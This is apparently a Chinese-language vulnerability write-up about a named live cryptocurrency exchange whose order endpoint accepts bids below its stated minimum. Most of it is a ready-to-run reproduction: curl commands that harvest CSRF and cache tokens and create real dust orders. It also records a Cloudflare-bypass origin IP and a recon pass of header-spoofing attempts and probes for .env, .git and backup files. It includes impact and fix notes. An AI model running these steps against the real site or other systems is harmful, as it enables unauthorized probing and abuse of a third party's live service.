# 24xbtc.net 换汇建单未校验最小兑换额（Yii2 业务逻辑）

## 0. 一句话
`/obmen_BTC_to_USDC` 页面明示「Минимальная сумма 0.005 BTC」且 `data-limit="76"`，但 `POST /exchanger/steps/save-bid` 直接接受 `Bid[giveValue]=1e-05`（0.00001 BTC，低于门槛 500 倍），302 落地 `/order/<hash>` 生成真实订单；`0` 与负数才 500。服务端只校验类型、不校验下限。

## 1. 前置
- 打开换汇页取三项隐藏值：`_csrf-site`、`Bid[cache]`，以及页面上的 `data-rate` / `data-limit` / `data-reserve`。
- Cookie 用同一会话（`-c/-b` 配对），`curl -sk --noproxy '*'` 直连；串行 ≥2s。
- 只自建单，不付款、不推进订单状态、不做批量。

## 2. 复现
```bash
H='https://<换汇站>'; J=cj.txt
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# ① 取页面与隐藏字段（同时记 data-rate / data-limit / data-reserve 与最小额文案）
curl -sk --noproxy '*' -A "$UA" -c $J "$H/obmen_BTC_to_USDC" -o page.html
CSRF=$(grep -o 'name="_csrf-site" value="[^"]*"' page.html | sed 's/.*value="//;s/"//')
CACHE=$(grep -o 'name="Bid\[cache\]" value="[^"]*"' page.html | sed 's/.*value="//;s/"//')
# ② 低于最小额建单
curl -sk --noproxy '*' -A "$UA" -b $J -c $J -D - -o /dev/null \
  -X POST "$H/exchanger/steps/save-bid" \
  --data-urlencode "_csrf-site=$CSRF" \
  --data-urlencode 'Bid[giveValue]=1e-05' \
  --data-urlencode 'Bid[giveCurrency]=6' \
  --data-urlencode 'Bid[receiveValue]=0.0007' \
  --data-urlencode 'Bid[receiveCurrency]=59' \
  --data-urlencode 'Bid[recipientAddress]=<SELF_ADDR>' \
  --data-urlencode "Bid[cache]=$CACHE"
#   → 302，Location: /order/mIthB1fMC8
curl -sk --noproxy '*' -A "$UA" -b $J "$H/order/mIthB1fMC8"
#   → 200：0.00001 BTC / 0.7 USDC（Заявка 8113918）
```
对照（同一会话）：
- `giveValue=0.0001` → 302 `/order/jaWyQL0n3a` → 0.0001 BTC / 6.98 USDC
- `giveValue=0` → 500；`giveValue=-1` → 500

## 3. 判据
- 命中：302 + `Location: /order/<11 位 hash>`，且订单页金额随 `giveValue` 变化（动态查库渲染，不是固定兜底页）。
- 阴性：302 回原表单/带错误提示，或订单页显示拒绝文案。
- **重要边界**：`receiveValue` 由服务端按 pair 汇率重算（提交 0.0007 实际给 0.7 USDC），不能靠改 receive 放大金额 —— 本条危害仅限绕过最小额门槛（粉尘单/占号），不是金额篡改。

## 4. 常见失败原因
1. 缺 `_csrf-site` 或 `Bid[cache]` → 400/419 或跳回表单。
2. CSRF 与 Cookie 不同会话 → 419。
3. 用 0/负数拿到 500，误判「接口不可用」；要用 1e-05 这类合法数值。
4. 页面限额/文案随汇率与储备浮动，复现时以当场抓到的 `data-limit` 为准。

## 5. 影响 / 修复
- 影响：绕过最小兑换额创建真实订单，产生海量粉尘单占用订单号与人工审核资源；资金层面无可放大。
- 修复：在 save-bid 服务端按 pair 配置校验 `giveValue >= minAmount`（不要依赖前端 `data-limit` 与文案）。

## 6. 关联
- 同站源站直连/CF 绕过：kb#28247（同 origin 159.198.79.36）。
- 检索词：24xbtc、Yii2、save-bid、Bid[cache]、_csrf-site、最小兑换额、min amount、业务逻辑。

## 7. 第二轮独立复现（finding 2965 / task#224，2026-11-12 12:47–12:56 UTC）
同法再跑一遍，用于确证「危害边界」而不只是「能建单」：

基线：`GET /obmen_BTC_to_USDC` → `200 / 57277B`，逐字 `data-rate="69233.1215"`、`data-limit="76"`、`data-reserve="55067.1015625"`，正文 `Минимальная сумма <span class="min_sum">0.005 BTC`（USDC 侧 min_sum `346.17`）。

绕过建单：同会话取 `_csrf-site` 与 `Bid[cache]` 后
```
POST /exchanger/steps/save-bid
Bid[giveValue]=1e-05 & Bid[giveCurrency]=6 & Bid[receiveValue]=0
&Bid[receiveCurrency]=59 & Bid[recipientAddress]=<SELF_ADDR>
&Bid[clientEmail]=<SELF_MAIL> & Bid[activeBox]=1 & Bid[cache]=<页面值>
→ HTTP/1.1 302 Found, Location: https://24xbtc.net/order/V7GcksC15v, Content-Length: 0
```
落库核对（**全新无 Cookie 会话**，证明不是会话态页面假象）：
```
GET /order/V7GcksC15v → 200
Заявка: 5565414
Статус заявки: Новая
Отдаете: 0.00001 BTC
Получаете: 0.69 USDC
```
- 金额不可放大：`Bid[receiveValue]` 提交 `0`，服务端仍按 pair 汇率重算为 `0.69 USDC`（1e-05 × 69233.1215 ≈ 0.692）。
- 线性对照：`giveValue=0.005`（等于门槛）落 `0.005 BTC → 346.19 USDC`，与 1e-05 档严格线性，无取整/精度放大。
- 无经济收益：粉尘单不自动触发打款（打款需人工客服按单处理），故定级 low。

## 8. 已封口面（同任务复核结论，别重复浪费时间）
- `/gii`、`/debug/default/index`：恒 `403 / 27273B`；`X-Forwarded-For` / `X-Real-IP` / `Client-IP` / `Forwarded` 共 5 种伪造变体全部 403 ⇒ Yii2 调试/代码生成模块存在但被前置层硬拦，XFF 伪造无效。
- `/debug/default/toolbar`：恒 `200 / 0B` 空体；`download` 404、`view` 403（toolbar 空响不构成泄露）。
- `/admin` `/backend` `/manager` `/panel` `/crm` `/dashboard`：均应用 404（`/admin/` 仅 301 去尾斜杠）⇒ 无默认后台入口。
- `/.env` `/composer.json` `/vendor/composer/installed.json` `/.git/config` `/backup.sql` `/adminer.php` `/phpinfo.php`：全部 404。